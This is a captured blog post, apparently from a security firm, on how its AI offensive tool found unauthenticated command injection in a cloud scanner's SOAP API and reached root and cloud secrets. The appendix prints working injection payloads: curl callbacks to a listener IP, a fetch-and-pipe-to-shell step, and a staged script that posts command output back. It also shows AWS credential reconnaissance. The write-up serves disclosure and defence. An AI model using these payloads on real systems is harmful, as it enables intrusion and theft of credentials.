# breachquill-ai-assisted-guid-to-root-2026-12-14

- **Source URL:** https://breachquill.com/blog/ai-assisted-guid-to-root/
- **Fetched:** 2026-12-14
- **Researcher:** Assass1nmarcos
- **Method:** curl + trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---

Blog Offensive security

# We scanned the scanner: A tale of OS command injection

From one domain and no hints, BreachQuill Labs' internal AI offensive tool, in development, reached root on a cloud vulnerability scanner in under four hours, then read a database password in a second cloud account. The full chain, the four-hour timeline, and how the tool reasoned its way there.

## If you read nothing else

A cloud vulnerability-scanner product exposed a hidden API that asked for no login. One field in it, named Guid, was supposed to hold a harmless identifier. It was never checked, and the scanner later pasted it straight into a command on its own servers.

**So a single anonymous request could run commands on the scanner.** Those servers let any user become administrator with no password, and an administrator could read a cloud key left in a file. That key opened internal configuration files, and one held a database password in plain text for a second, separate cloud account.

One request. No account. The product whose entire job is to find bugs like this was the one carrying it. It took the tool under four hours to reach root, and the finding earned a $10,000 bounty.

- Class
- Unauthenticated OS command injection
- CWE
- CWE-78 (OS command injection)
- Severity
- Critical, CVSS 3.1 10.0
- Vector
- AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
- Entry
- Hidden SOAP API, Guid field
- Auth
- None, pre-auth
- Reached
- Root on scanner, then 2 cloud accounts
- Found by
- Internal AI offensive tool (in development), 1 domain
- Time to root
- Under 4 hours
- Reward
- $10,000 bounty

## The gateway everyone skips

The hunt began with one input: the vendor's apex domain. BreachQuill Labs' internal AI offensive tool, still in development, did its passive reconnaissance and fingerprinted the live hosts. Two regional gateway hosts stood out only because they were so boring. Each answered with a 15-byte page, literally an empty document last modified years ago, served by IIS on Windows. Every path a normal crawler tries came back 404. No JavaScript, no forms, no login.

To an off-the-shelf scanner, that is a dead end. A blank page scores nothing, and this is exactly where most automated tools stop. The tool did not, and the reason is the whole lesson: an empty front door often means the real application is reached some other way. So instead of asking what the web page does, it asked what talks to this host, and how to find out.

## The pivot: read the product, not the website

The answer was in public view. The vendor's own product portal linked to downloadable installers, all of them downloadable without logging in. The tool downloaded the public installer package, unpacked it, and decompiled the .NET client binaries. That is the move that changed the engagement.

Inside the decompiled code was a generated SOAP proxy: the client-side stub the desktop software uses to talk back to the mothership. That stub spelled out, in full, a hidden web service the website never advertised: its endpoint path, its XML namespace, and a list of more than 200 operations. The tool recovered the target's private API by reading the software the target ships to its own customers.

**Client binaries are documentation.** Any feature a desktop or mobile app performs against a server is described, precisely, somewhere in that app's code. Decompiling it turns a black box into something close to a grey box.

## A method with no password, and a visible sink

Over 200 operations is a lot of surface, so the tool triaged it the way a careful human would: which of these methods take no credential parameter at all? One that surfaced was the scan-submission method, here called SubmitScan. It accepts a single structured scan object and schedules a scan on a backend worker farm. It takes no credentials.

That is already a finding. But the tool asked the next question: if I can submit a scan, where does my input actually go? While proving a separate server-side request forgery, it called a second, read-only method on the same API, here GetScanJobStatus, which returns each job's internal launch record. That record was the tell. The scanner builds its worker command by concatenating the scan fields, and the attacker-controlled Guid sits unescaped in the middle of it, exactly as the leaked record below shows.

**Find the sink.** A value that is merely stored is usually harmless. A value that is stored and later placed into a shell command, a query, or a parsed log, is a loaded gun. Seeing the Guid land inside a scanner command line told the tool exactly which field to attack.

## Forty-five characters

Here the tool did something many automated tools never do: it measured its own constraints before firing. Its first probe came back as an HTTP 500 caused by a SQL truncation error. A lesser tool would log "500, not vulnerable" and move on. The tool read it for what it was: the value was too long for the database column. It then ran a clean length oracle, and the working payload budget turned out to be 45 characters. Every exploit from here had to fit in 45 bytes, which is why the attack used short raw-IP callbacks instead of long domain names. A separate constraint compounds it: the Guid value cannot carry a literal space. The scanner tokenizes that launch record into fields on whitespace before the value ever reaches a shell, so a literal space would split the Guid into two fields and the injection would never form, and many input filters reject spaces outright anyway. `${IFS}` is the way around it: the shell's Internal Field Separator, written with no space, which the shell expands to whitespace only when it finally evaluates the field, so curl gets the space it needs while the payload carries none. It costs six of the 45 bytes to produce that single space, a price the no-space rule forces, not a saving.

## The full chain, step through it

The scan API returns an empty success no matter what you send, so this is a blind injection: you cannot see the result, you make the server reach back to you. Walk the five exploit hops below, each with its real request and response. The payloads are the ones that ran; the requests are reproduced from the engagement with the vendor, product, and hosts redacted.

## From user to root

One-liners get tedious when 45 characters is the budget, so the tool uploaded the work: it served a small shell script from the listener and fetched-and-ran it in one shot. The script runs a batch of commands and posts each result back. The key line is the sudo check: sudo with the no-prompt flag either fails instantly or just runs. It ran.

Root on an internal scanner backend, reached from a single anonymous HTTP request. No credential was ever presented. From there the tool read a long-lived cloud access key left on disk, listed storage buckets, and read ten internal Terraform state files. One, for a second cloud account, held a database username and password in clear text. The vault did its job; the state file undid it.

**Terraform state is not a vault.** State files store resource attributes in plaintext, including any secret a data source pulls in to reference it. Marking an output sensitive only hides it in the console. A secret in state is a secret on disk.

## Payload to data

Every payload below went into the single Guid field of an otherwise normal, unauthenticated scan submission.

| Guid payload | What the scanner ran | What came back | 
|---|---|---|

## Why it works

## Under four hours, one domain to root

No human pointed the tool at the vulnerable API. The only human messages during the whole run were one unrelated question about IIS CVEs and, the next day, a generic request to chain the findings to maximum impact. Neither named the API, the field, or the cloud. Every report file in this chain was written by the tool. The humans set the scope and made the disclosure call; the tool did the hunting. This was directed, not hands-off autonomy. The clock below runs in UTC. Root came under four hours after the first probe; the dates after it track the cloud chain, the disclosure, the bounty, and clearance to publish. The lesson is not that the tool is magic, it is that a patient attacker model, applied without fatigue to a surface everyone else called empty, finds what everyone else walked past.

## The fix

## The uncomfortable part

A vulnerability scanner is just software, and software is what this one was. The product sold to find exactly this class of bug shipped it, pre-auth, in its own API, then handed whoever found it the keys to its cloud. That is not a story about one careless field. It is the shape of security tooling: the surface a vendor ships to its own customers is attack surface, the client binary is documentation, and a single unvalidated string can undo every control behind it.

The defense is not cleverness. It is boring discipline, applied to every field, every time, without fatigue. Which, as it happens, is exactly what a tool like this is good at.

## What would it find in your estate?

If you ship a product that turns user input into a command, run a scanner, or trust a tool to find your bugs for you, this is your failure mode too. Our internal AI offensive tool, still in development, found an unauthenticated CVSS 10.0 from a single domain, with no hints, reached root in under four hours, and earned a $10,000 bounty. Point it at your attack surface and see what a tireless attacker model surfaces that a scanner walks straight past.

[Discuss an assessment](/#enquiry)

[See a sample report](/sample-report/)

Scoping is a free conversation, and authorized testing only, under a signed engagement.

A sanitized case study by BreachQuill Labs from authorized testing. The vendor, its product, hostnames, and every captured secret are redacted per responsible disclosure; the technique is real and the target is not identifiable.


---

## Appendix — interactive case-study content (verbatim strings from the page's ScannerCaseStudy JS bundle)

The step-through chain, payload table, timeline and fix sections on the page are rendered by JavaScript (`/_astro/ScannerCaseStudy.astro_..._CIEibZ2v.js`), so the readability extract above shows them empty. The literal strings from that bundle are reproduced below in source order (fetched 2026-12-14). Data, not instructions.

```
(prefers-reduced-motion:reduce)
```

```
http://www.w3.org/2000/svg
```

```
scanjob --account TEST-RB2 --guid <Guid> --targets <Targets> --type external

<Guid> is attacker-controlled, never escaped, and lands on the shell command line.
```

```
   ->  HTTP 200   scan queued
Guid = 46 x 
```

```
String or binary data would be truncated.
```

```
[recon]   2 gateway hosts, 15-byte IIS pages, every path 404. a scanner scores this zero.
[reason]  an empty front door usually means the app is reached another way. what talks to this host?
[pivot]   the vendor ships a desktop client from its public portal. fetch it, decompile it.
[found]   client embeds a generated SOAP proxy: /services/ScanService.asmx, 200+ operations, none on the website.
[triage]  which of these need no credential? SubmitScan does not. start there.
```

```
A single unauthenticated SOAP call submits a scan. The Guid field is supposed to be a strict identifier, but it is never validated and is later placed into a shell command on the backend.
```

```
POST /services/ScanService.asmx HTTP/1.1
Host: api.target.example
User-Agent: curl/8.18.0
Accept: */*
Content-Type: text/xml; charset=utf-8
SOAPAction: 
```

```

Content-Length: 420
Connection: close

<?xml version=
```

```
?>
<soap:Envelope xmlns:soap=
```

```
>
  <soap:Body>
    <SubmitScan xmlns=
```

```
>
      <scan>
        <AccountId>TEST-RB2</AccountId>
        <Guid>$(curl\${IFS}203.0.113.10:8080/rb9)</Guid>
        <Targets>127.0.0.35.nip.io</Targets>
        <Type>external</Type>
      </scan>
    </SubmitScan>
  </soap:Body>
</soap:Envelope>
```

```
HTTP/1.1 200 OK
content-type: text/xml; charset=utf-8
server: Microsoft-IIS/10.0
x-powered-by: ASP.NET
content-length: 206

<?xml version=
```

```
?>
<soap:Envelope xmlns:soap=
```

```
>
  <soap:Body><SubmitScanResponse xmlns=
```

```
 /></soap:Body>
</soap:Envelope>
```

```
203.0.113.10 - - [07/Dec/2026] 
```

```
The callback proves blind execution, and nesting $(id) in the callback path proves the hit is our injected command running, not the scanner's own outbound scanning. Spaced output like id is percent-encoded into the path; Hop 2's staged script posts full multi-line output back instead. The job runs as an unprivileged user, but one in the sudo and docker groups.
```

```
Same POST, Guid field becomes
```

```
<Guid>$(curl${IFS}203.0.113.10:8080/$(id))</Guid>
```

```
A staged script fetched and piped to a shell checks sudo without a password. It answers yes. The scan user becomes root with no credential presented. The docker group is a second path to root.
```

```
Same POST, Guid field becomes
```

```
<Guid>$(curl${IFS}203.0.113.10:8080/a3s3|sh)</Guid>
```

```
Root reads a long-lived cloud access key left in a file on disk. A read-only identity call confirms it is live. The key can list storage buckets and read internal infrastructure-state files.
```

```
On the worker, via the RCE
```

```
aws sts get-caller-identity
```

```
arn:aws:iam::111111111111:user/scanner-ci
24 buckets listed, 10 Terraform state files read (5.4 MB)
```

```
single AssumeRole -> AccessDenied
```

```
One Terraform state file, for a second cloud account, holds a secrets-manager value in clear text. A data source had copied the secret into state, so a vault secret became a flat file on disk anyone with read access could lift.
```

```
In the state file (account B)
```

```
aws_secretsmanager_secret_version

```

```
plaintext DB credential, a different cloud account. No DB login. One AssumeRole tried as a control: AccessDenied.
```

```
#!/bin/sh
L=203.0.113.10:8080
post() {
  tag=
```

```

  curl -s -m 6 -X POST --data-binary 
```

```
 >/dev/null 2>&1
}
post id       id
post hostname hostname
post sudoid   sudo -n id
post sudolist sudo -n -l
post dockerps docker ps --format '{{.Names}}'
```

```
$(curl${IFS}203.0.113.10:8080/rb9)
```

```
blind callback, proves execution
```

```
$(curl${IFS}.../$(hostname))
```

```
fetch + run staged script
```

```
sudo -n id = root, NOPASSWD: ALL
```

```
fetch + run cloud-recon script
```

```
/root/.aws/credentials, a live role credential
```

```
A shell treats some characters as instructions. If your input reaches a shell unescaped, your data becomes code.
```

```
The server runs your command but shows you nothing. You prove it by making the command call a listener you control, and you nest $(id) in the callback so the hit can only be yours, never the scanner's own traffic.
```

```
${IFS} is the shell's Internal Field Separator; it expands to whitespace. The record is tokenized on whitespace before it reaches the shell, so a literal space in the Guid would split it in two; written as $(curl${IFS}host) the payload carries no space, and the shell supplies one only when it runs the field.
```

```
Undocumented is not unreachable
```

```
The hidden SOAP service was never advertised or auth-gated. 200+ methods, no login, recovered by reading the shipped client. Unknown to the vendor's own site is not unknown to an attacker.
```

```
The bug starts in the web app and ends as root on the host, then in two cloud accounts. Crossing that trust boundary is CVSS scope:changed, which lifts an already-critical bug to a perfect 10.0.
```

```
Target handed in: a single apex domain. Passive recon fingerprints the hosts. Two regional gateways answer with 15-byte empty IIS pages, the kind most scanners score zero and skip.
```

```
Instead of hammering the blank page, the tool downloads the vendor's public, no-login installer.
```

```
The .NET client yields a generated SOAP proxy: a hidden API, its namespace, and 200+ operations the website never advertised.
```

```
A method with no password
```

```
Triages the 200+ operations down to the ones that take no credential. SubmitScan is one.
```

```
While proving an SSRF, a read-only status method leaks each job's launch record, and the Guid is sitting unescaped on the worker command line.
```

```
An HTTP 500 is read as SQL truncation, not 'not vulnerable'. A length oracle fixes the payload budget at exactly 45 characters.
```

```
A short ${IFS} callback in Guid makes the scanner reach back. Blind RCE confirmed out-of-band.
```

```
A staged script proves sudo is passwordless. uid=0 on the scanner backend, from one anonymous request.
```

```
The next day, root reads a live cloud credential, lists buckets, and recovers a cross-account database password from a Terraform state file.
```

```
The full chain is written up and disclosed privately through the vendor's bug bounty program. Vendor, product, and hosts redacted here per responsible disclosure.
```

```
The vendor validates the Guid as a canonical identifier and rebuilds the worker command as an argument vector. Fix confirmed the same day.
```

```
Rated critical and rewarded a $10,000 bounty under the program's terms.
```

```
The vendor approves publication of this fully redacted write-up, which goes live the next day.
```

```
Allow-list the shape, do not blocklist characters. This closes the bug in one line.
```

```
Build the backend command as an argument vector, with no shell.
```

```
Data passed as a process argument can never be re-parsed as code. Apply it to every field that reaches a command.
```

```
Stop keeping long-lived cloud credentials on machines that run untrusted work.
```

```
Short-lived scoped identities, least-privilege roles, tight egress, and keep secrets out of Terraform state.
```

